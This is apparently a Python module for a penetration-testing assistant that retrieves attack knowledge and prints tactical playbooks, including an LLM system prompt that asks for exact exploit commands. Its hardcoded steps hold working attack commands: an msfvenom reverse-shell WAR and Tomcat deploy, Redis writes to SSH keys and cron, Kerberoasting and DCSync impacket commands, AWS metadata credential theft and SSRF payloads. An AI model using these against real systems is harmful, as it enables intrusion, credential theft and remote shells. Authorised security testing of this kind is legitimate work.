"""
Unified Pentest Copilot & RAG Knowledge Base Advisor
Allows human pentesters to ask natural-language questions when stuck during an assessment.
Queries all 4 Vector Knowledge Bases (CAPEC, Nuclei, SecLists Payloads, API Schemas)
and synthesizes actionable attack scenarios, ready-to-use payloads, and CLI commands.
"""

import asyncio
import json
import logging
import re
import sys
import time
from pathlib import Path
from typing import Any, Dict, List, Optional

from core.capec_rag import capec_vector_rag
from core.nuclei_rag import nuclei_vector_rag
from core.payload_rag import payload_vector_rag
from core.api_rag import api_vector_rag
from config import config

logger = logging.getLogger("ai_asset_discovery.core.advisor")


class PentestRAGAdvisor:
    """
    Intelligent Offensive Security Copilot powered by Multi-Vector RAG.
    Connects human operator queries with MITRE CAPEC, Nuclei templates, SecLists payloads,
    and target API schemas.
    """

    @staticmethod
    def query_knowledge_bases(query: str, top_k_each: int = 4) -> Dict[str, Any]:
        """
        Simultaneously queries all vector stores for relevant attack techniques,
        templates, and payloads in sub-50ms.
        """
        t0 = time.time()

        # 1. MITRE CAPEC Attack Patterns
        capec_hits = capec_vector_rag.query_semantic(query, top_k=top_k_each)

        # 2. Nuclei Scan Templates
        nuclei_hits = nuclei_vector_rag.query_semantic(query, top_k=top_k_each, min_severity="medium")

        # 3. SecLists Exploitation Payloads
        # Detect primary vulnerability class from query
        q_lower = query.lower()
        vuln_filter = None
        for vclass in ["sqli", "cmdi", "lfi", "xss", "ssti", "ssrf", "xxe", "nosqli", "crlf"]:
            if vclass in q_lower or (vclass == "sqli" and "sql" in q_lower) or (vclass == "cmdi" and ("command" in q_lower or "rce" in q_lower)) or (vclass == "lfi" and ("inclusion" in q_lower or "traversal" in q_lower)):
                vuln_filter = vclass
                break

        payload_hits = payload_vector_rag.query_semantic(query, top_k=6, vuln_type_filter=vuln_filter)

        # 4. Target API Endpoints (if API query)
        api_hits = []
        if any(k in q_lower for k in ("api", "endpoint", "route", "swagger", "openapi", "bola", "idor", "auth", "token")):
            api_hits = api_vector_rag.query_semantic(query, top_k=top_k_each)

        # 5. HackTricks & HackTricks Cloud Offensive Security Encyclopedia
        hacktricks_hits = []
        try:
            from core.hacktricks_rag import hacktricks_vector_rag
            hacktricks_hits = hacktricks_vector_rag.query_semantic(query, top_k=3)
        except Exception as e:
            logger.debug(f"HackTricks retrieval error: {e}")

        retrieval_time_ms = (time.time() - t0) * 1000

        return {
            "query": query,
            "retrieval_time_ms": round(retrieval_time_ms, 2),
            "capec_patterns": capec_hits,
            "nuclei_templates": nuclei_hits,
            "seclists_payloads": payload_hits,
            "api_endpoints": api_hits,
            "hacktricks_guides": hacktricks_hits,
        }

    @staticmethod
    def _extract_hacktricks_guide(filepath: str, section_title: str, query: str = "", max_chars: int = 900) -> str:
        """
        Dynamically extracts the actual text, tactical instructions, and code blocks
        for a section from the HackTricks markdown file.
        """
        try:
            fpath = Path(filepath)
            if not fpath.is_file():
                return ""
            c = fpath.read_text(encoding="utf-8", errors="ignore")
        except Exception:
            return ""

        # Clean markdown includes, figures, and images
        c = re.sub(r"\{\{#include.*?\}\}", "", c)
        c = re.sub(r"!\[.*?\]\(.*?\)", "", c)
        c = re.sub(r"<figure>.*?</figure>", "", c, flags=re.DOTALL)

        secs = list(re.finditer(r"^##\s+(.+)$", c, re.MULTILINE))
        if not secs:
            return c[:max_chars].strip()

        # If operator specifically asked for RCE or Exploitation, check if an RCE/Exploit section exists in this file
        target_sec = section_title
        q_lower = query.lower()
        if any(term in q_lower for term in ("rce", "remote code", "exploit", "shell", "privilege escalation", "privesc")):
            for m in secs:
                m_title = m.group(1).lower()
                if "rce" in m_title or "exploit" in m_title or "privilege escalation" in m_title:
                    target_sec = m.group(1).strip()
                    break

        for i, m in enumerate(secs):
            header = m.group(1).strip()
            if header.lower() == target_sec.lower() or target_sec.lower() in header.lower():
                start = m.end()
                end = secs[i + 1].start() if i + 1 < len(secs) else len(c)
                body = c[start:end].strip()
                return body[:max_chars].strip()

        # Fallback to first section
        start = secs[0].end()
        end = secs[1].start() if len(secs) > 1 else len(c)
        return c[start:end][:max_chars].strip()

    @staticmethod
    def _generate_tailored_playbook(query: str, rag_results: Dict[str, Any]) -> List[str]:
        """
        Generates scenario-specific tactical next steps rather than generic boilerplate.
        """
        q = query.lower()

        # 1. Apache Tomcat
        if "tomcat" in q:
            return [
                "**Authenticate to Manager**: Navigate to `http://<TARGET>:8080/manager/html` and log in with identified credentials.",
                "**Verify Role Permissions**: Confirm if account holds `manager-gui` (HTML upload) or `manager-script` (curl/CLI text API).",
                "**Generate WAR Reverse Shell**: Run `msfvenom -p java/jsp_shell_reverse_tcp LHOST=<YOUR_IP> LPORT=4444 -f war -o shell.war`",
                "**Deploy WAR File**: Upload via web interface 'WAR file to deploy' section, or via CLI: `curl --upload-file shell.war -u 'user:pass' 'http://<TARGET>:8080/manager/text/deploy?path=/shell'`",
                "**Trigger & Catch Shell**: Start listener (`nc -lvnp 4444`), then execute `curl http://<TARGET>:8080/shell/shell.jsp`.",
                "**Post-Exploitation**: Inspect `conf/tomcat-users.xml`, search for cleartext DB passwords in `conf/server.xml` and `conf/context.xml`."
            ]

        # 2. Redis
        if "redis" in q:
            return [
                "**Verify Unauthenticated Access**: Run `redis-cli -h <TARGET> info` to inspect Redis version and OS.",
                "**Check Config Directory**: Execute `CONFIG GET dir` and `CONFIG GET dbfilename` to test write privileges.",
                "**Vector A (SSH Key Write)**: Set dir to `/root/.ssh/`, filename `authorized_keys`, and write public key string.",
                "**Vector B (Webroot PHP Shell)**: If Apache/Nginx is present, set dir to `/var/www/html/` and save a PHP shell.",
                "**Vector C (Cron Job)**: On Linux, set dir to `/var/spool/cron/crontabs/` or `/etc/cron.d/` with shell payload.",
                "**Vector D (Rogue Server RCE)**: If Redis >= 4.0 and sandboxed, use `redis-rogue-server` to load a compiled `.so` module."
            ]

        # 3. Active Directory: Kerberoasting
        if "kerberoast" in q or "getuserspns" in q:
            return [
                "**Discover SPNs**: Request service tickets with `impacket-GetUserSPNs <DOMAIN>/<USER>:<PASS> -dc-ip <DC_IP> -request`",
                "**Extract Hashes**: Output hashes to file: `impacket-GetUserSPNs ... -outputfile kerberoast.hashes`",
                "**Crack Hashes Offline**: Run Hashcat against wordlist: `hashcat -m 13100 kerberoast.hashes /path/to/passwords.txt --force`",
                "**Privilege Pivot**: Use cracked service account credentials to access WinRM, SMB, or SQL Server instances."
            ]

        # 4. Active Directory: AS-REP Roasting
        if "as-rep" in q or "dont_req_preauth" in q:
            return [
                "**Query No-Preauth Users**: Run `impacket-GetNPUsers <DOMAIN>/ -usersfile users.txt -no-pass -dc-ip <DC_IP> -format hashcat -outputfile asrep.hashes`",
                "**Crack Ticket Offline**: Run `hashcat -m 18200 asrep.hashes /path/to/passwords.txt -r rules/best64.rule`",
                "**Enumerate Domain**: Authenticate with cracked credential via BloodHound (`bloodhound-python`) to map escalation paths."
            ]

        # 5. Active Directory: DCSync
        if "dcsync" in q or "ntds" in q or "secretsdump" in q:
            return [
                "**Verify Replication Rights**: Confirm user has `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All`.",
                "**Execute DCSync**: Run `impacket-secretsdump <DOMAIN>/<USER>:<PASS>@<DC_IP> -just-dc-ntlm`",
                "**Golden Ticket / Pass-the-Hash**: Use extracted `krbtgt` NTLM hash to forge Golden Tickets (`impacket-ticketer`)."
            ]

        # 6. Cloud: AWS IAM / IMDS
        if "aws" in q or "imds" in q or "s3" in q:
            return [
                "**Extract Role Credentials**: Query `http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE_NAME>` for AccessKey, SecretKey, Token.",
                "**Bypass IMDSv2 (if required)**: Issue PUT request: `TOKEN=$(curl -X PUT 'http://169.254.169.254/latest/api/token' -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600')`",
                "**Enumerate Permissions**: Run `aws sts get-caller-identity` followed by `pacu` or `enumerate-iam`.",
                "**Privilege Escalation**: Test known policy escalations (e.g. `iam:PassRole` + `ec2:RunInstances`, `iam:CreateAccessKey`, `lambda:UpdateFunctionCode`)."
            ]

        # 7. SSRF
        if "ssrf" in q:
            return [
                "**Probe Internal Network**: Test access to `127.0.0.1`, `localhost`, and internal RFC1918 subnets (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`).",
                "**Cloud Metadata Check**: Target `http://169.254.169.254` (AWS/GCP/Azure) and `http://metadata.google.internal` (with `Metadata-Flavor: Google`).",
                "**Protocol Smuggling**: Test URL schemes: `file:///etc/passwd`, `gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0ainfo%0d%0a`, `dict://`.",
                "**Bypass Filters**: Use alternate IP encodings (decimal, hex, octal: `2130706433`), 0.0.0.0, or DNS rebinding (`rbndr.us`)."
            ]

        # Generic High-Value Pentest Playbook
        return [
            "**Baseline Validation**: Send one safe probe payload from above to record differential response codes, sizes, and headers.",
            "**Filter / WAF Evasion**: If blocked by 403/406, apply URL/Unicode encoding, chunked transfer, or alternative syntax shown in the guide.",
            "**Escalation & Chaining**: Follow the HackTricks tactical checklist above to pivot from discovery to code execution or privilege escalation."
        ]

    @classmethod
    def format_advisor_response(cls, rag_results: Dict[str, Any]) -> str:
        """
        Synthesizes the retrieved multi-vector knowledge into a structured,
        actionable pentest scenario and execution plan with full guides and code blocks.
        """
        query = rag_results["query"]
        dur = rag_results["retrieval_time_ms"]
        capec = rag_results["capec_patterns"]
        nuclei = rag_results["nuclei_templates"]
        payloads = rag_results["seclists_payloads"]
        apis = rag_results["api_endpoints"]
        hacktricks = rag_results.get("hacktricks_guides", [])

        lines = [
            f"### 🛡️ RAG Pentest Advisor Analysis ({dur:.1f}ms)",
            f"> **Operator Scenario**: *\"{query}\"*",
            "",
        ]

        sec_idx = 1

        # 1. Threat Modeling & Adversary Attack Path (CAPEC)
        valid_capec = [c for c in capec if c.get("similarity_score", 1.0) >= 0.45]
        if valid_capec:
            lines.append(f"#### {sec_idx}. Adversary Attack Path & Chaining Scenario (CAPEC)")
            sec_idx += 1
            for c in valid_capec[:2]:
                lines.append(f"* **{c['name']} ({c['capec_id']})** — Severity: `{c.get('severity', 'High')}`")
                raw_desc = c.get("description", "")
                clean_desc = re.sub(r"<[^>]+>", "", raw_desc).replace("\n", " ").strip()
                desc_snippet = (clean_desc[:220] + "...") if len(clean_desc) > 220 else clean_desc
                lines.append(f"  * **Mechanism**: {desc_snippet}")
                if c.get("prerequisites"):
                    raw_prereq = re.sub(r"<[^>]+>", "", str(c["prerequisites"])).replace("\n", " ").strip()
                    prereq = (raw_prereq[:160] + "...") if len(raw_prereq) > 160 else raw_prereq
                    lines.append(f"  * **Prerequisite**: `{prereq}`")
                if c.get("cwes"):
                    lines.append(f"  * **Associated CWEs**: {', '.join(c['cwes'][:4])}")
            lines.append("")

        # 2. Targeted Exploitation & Injection Payloads (SecLists)
        # Check if query is asking for web injection/fuzzing vs infrastructure/AD/cloud
        q_lower = query.lower()
        is_web_injection = any(k in q_lower for k in ("sqli", "sql", "xss", "ssrf", "lfi", "rfi", "ssti", "cmdi", "command", "jwt", "traversal", "injection", "fuzz"))
        if payloads and is_web_injection:
            lines.append(f"#### {sec_idx}. Ready-to-Test Injection Payloads (from SecLists)")
            sec_idx += 1
            lines.append("Copy and inject into target parameters or headers:")
            lines.append("```text")
            for p in payloads[:5]:
                raw_payload = p.get("payload", "").strip()
                vtype = p.get("vuln_type", "").upper()
                tech = p.get("tech_stack", "")
                lines.append(f"[{vtype} | {tech}] {raw_payload}")
            lines.append("```")
            lines.append("")

        # 3. Pinpointed Verification Scan (Nuclei)
        relevant_nuclei = [n for n in nuclei if n.get("similarity_score", 1.0) >= 0.65]
        if relevant_nuclei:
            lines.append(f"#### {sec_idx}. Recommended Automated Scan Templates (Nuclei)")
            sec_idx += 1
            lines.append("Execute these targeted templates directly to verify the vulnerability:")
            template_paths = []
            for n in relevant_nuclei[:3]:
                tname = n.get("name", n.get("template_id"))
                sev = n.get("severity", "medium").upper()
                fp = n.get("filepath", "")
                lines.append(f"* **[{sev}] {tname}** (`{Path(fp).name}`)")
                if fp:
                    template_paths.append(fp)

            if template_paths:
                sample_t = template_paths[0]
                lines.append("")
                lines.append("**Quick Execution Command:**")
                lines.append(f"```bash\nnuclei -u <TARGET_URL> -t \"{sample_t}\" -duc\n```")
            lines.append("")

        # 4. Correlated Target API Endpoints (if relevant)
        if apis:
            lines.append(f"#### {sec_idx}. Correlated Target API Endpoints")
            sec_idx += 1
            for a in apis[:3]:
                lines.append(f"* `{a['method']}` **{a['path']}** (Path Params: `{a['path_params']}`) [BOLA Candidate: `{a['is_bola_candidate']}`]")
            lines.append("")

        # 5. HackTricks & HackTricks Cloud Wiki Guidance (With Code Blocks & Full Excerpts)
        if hacktricks:
            lines.append(f"#### {sec_idx}. HackTricks Tactical Exploitation Methodology")
            sec_idx += 1
            for h in hacktricks[:2]:
                repo = h.get("repo", "HackTricks")
                title = h.get("title", "")
                sec = h.get("section", "")
                cat = h.get("category", "")
                fpath = h.get("filepath", "")
                score = h.get("similarity_score", 0.0)

                lines.append(f"##### 📖 [{repo}] {title} > {sec} (Match: `{score:.2f}`) [`{cat}`]")

                # Dynamically extract real guide content & code blocks from the source markdown
                guide_text = cls._extract_hacktricks_guide(fpath, sec, query=query, max_chars=800)
                if guide_text:
                    lines.append(guide_text)
                else:
                    lines.append(f"*Reference file: `{Path(fpath).name}`*")
                lines.append("")

        # 6. Strategic Actionable Next Steps
        lines.append(f"#### {sec_idx}. Actionable Next Steps & Execution Playbook")
        steps = cls._generate_tailored_playbook(query, rag_results)
        for i, s in enumerate(steps, 1):
            lines.append(f"{i}. {s}")

        return "\n".join(lines)

    @classmethod
    def advise_on_graph_node(cls, node_id: str, graph: Any) -> str:
        """
        Advises the operator on a specific node within the AttackSurfaceKnowledgeGraph.
        Triggers lazy enrichment on the node, inspects parent/child edges, and outputs
        the pinpointed tactical next steps.
        """
        node = graph.nodes.get(node_id)
        if not node:
            return f"? Node '{node_id}' not found in active Attack Surface Knowledge Graph."

        guidance = graph.ensure_enriched(node_id)

        lines = [
            f"### ?? Graph-RAG Node Analysis: `{node.id}` ({node.type.upper()})",
            f"> **Target Asset / Primitive**: *{node.label}*",
            "",
            "#### 1. Topological Relationships in Attack Graph",
        ]

        in_edges = [e for e in graph.edges if e.target == node_id]
        if in_edges:
            lines.append("**Preconditions / Reachability Paths:**")
            for e in in_edges:
                src = graph.nodes.get(e.source)
                src_label = src.label if src else e.source
                lines.append(f"* `{src_label}` ??[{e.relation}]??? `{node.label}`")
        else:
            lines.append("*Direct root entry point (no inbound prerequisites).*")
        lines.append("")

        out_edges = [e for e in graph.edges if e.source == node_id]
        if out_edges:
            lines.append("**Unlocked Attack Paths:**")
            for e in out_edges:
                tgt = graph.nodes.get(e.target)
                tgt_label = tgt.label if tgt else e.target
                lines.append(f"* `{node.label}` ??[{e.relation}]??? `{tgt_label}`")
            lines.append("")

        if guidance.get("hacktricks_guides"):
            lines.append("#### 2. Tactical Methodologies (from HackTricks)")
            for h in guidance["hacktricks_guides"]:
                lines.append(f"* **[{h.get('repo', 'HackTricks')}] {h.get('title')} > {h.get('section')}** (`{h.get('category')}`)")
            lines.append("")

        if guidance.get("nuclei_templates"):
            lines.append("#### 3. Recommended Automated Scan Templates (Nuclei)")
            for t in guidance["nuclei_templates"][:3]:
                lines.append(f"* `{Path(t).name}`")
            lines.append("")

        lines.append("#### 4. Immediate Recommended Action")
        steps = cls._generate_tailored_playbook(node.label, guidance)
        for i, s in enumerate(steps[:4], 1):
            lines.append(f"{i}. {s}")

        return "\n".join(lines)

    @classmethod
    def advise_with_llm(cls, query: str) -> str:
        """
        Combines multi-vector RAG retrieval with the configured LLM provider
        (Gemini, Ollama, OpenAI, etc.) for deep contextual reasoning and synthesis.
        Uses the UniversalChatClientFactory so the active LLM_PROVIDER is respected.
        Falls back gracefully to the rich pure-RAG report if LLM is unavailable.
        """
        rag_data = cls.query_knowledge_bases(query)
        rag_markdown = cls.format_advisor_response(rag_data)

        try:
            import asyncio
            from agent_framework import Agent
            from services.llm_factory import get_llm_client

            system_prompt = (
                "You are the Lead Senior Offensive Security Architect.\n"
                "Provide an immediate, authoritative, step-by-step penetration testing playbook.\n"
                "Be direct and tactical. Include the exact CLI commands, msfvenom payloads, curl flags, "
                "or impacket syntax provided in the knowledge base."
            )

            user_prompt = (
                f"Operator Scenario: \"{query}\"\n\n"
                f"--- GROUND TRUTH KNOWLEDGE BASE ARTIFACTS ---\n"
                f"{rag_markdown}\n\n"
                f"Synthesize the above into an expert, concise, step-by-step pentest action plan."
            )

            llm_client = get_llm_client()
            advisor_agent = Agent(
                client=llm_client,
                name="PentestRAGAdvisorAgent",
                instructions=system_prompt,
            )

            async def _run_advisor():
                response = await advisor_agent.run(user_prompt)
                return response.text if response and response.text else None

            llm_text = asyncio.run(_run_advisor())
            if llm_text and len(llm_text.strip()) > 50:
                provider = config.llm_provider.upper()
                header = f"### 🛡️ RAG Pentest Advisor (Synthesized with {provider})\n> **Operator Scenario**: *\"{query}\"*\n\n"
                return header + llm_text.strip()
        except Exception as e:
            logger.debug(f"LLM synthesis unavailable ({e}). Returning pure RAG report.")

        # Seamless fallback to rich RAG output
        return rag_markdown


# Global Singleton
pentest_advisor = PentestRAGAdvisor()

